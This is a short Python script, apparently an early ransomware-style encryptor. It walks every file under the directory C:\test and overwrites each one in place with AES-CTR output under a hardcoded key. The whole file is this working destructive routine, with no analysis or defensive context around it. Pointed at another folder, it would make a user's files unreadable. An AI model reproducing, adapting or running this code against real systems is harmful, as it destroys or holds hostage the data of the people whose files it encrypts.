from Crypto import Random
from Crypto.Cipher import AES
from Crypto.Util import Counter

import os
import os.path

key = b'\x87<"\xf6 \x93<\x03h\xd3\xea\x9c\x01\n-\xb1'
counter = Counter.new(128)
crypt = AES.new(key,AES.MODE_CTR,counter=counter)

def enc (fullpath , key ) :
    with open (fullpath , 'r+b') as f :  # to open the file . 
        plaintext = f.read(16)
        while plaintext :
            f.seek(-len(plaintext) , 1 )
            f.write(crypt.decrypt(plaintext))
            plaintext = f.read(16)

for dir , subdir , files in os.walk(r"C:\test"):
    for file in files :
        fullpath = os.path.join(dir,file)
        enc(fullpath , key )



